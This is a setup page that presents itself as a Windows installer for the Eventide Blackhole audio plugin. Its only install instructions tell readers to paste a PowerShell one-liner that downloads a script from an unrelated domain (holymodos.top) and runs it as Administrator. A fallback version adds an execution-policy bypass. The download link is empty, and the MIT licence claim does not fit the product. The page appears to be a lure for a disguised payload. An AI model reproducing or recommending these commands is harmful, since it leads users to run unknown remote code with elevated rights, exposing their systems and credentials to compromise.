# Eventide Blackhole Windows Setup Notes

[⬇ Download Eventide Blackhole for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Virtual instrument or effect plugin for DAWs
- Preset libraries and sound-design macros
- MIDI learn and automation lane support
- Low-latency processing in VST3/AAX hosts
- Layering, modulation, and FX routing

## License

MIT. See `LICENSE.txt`.
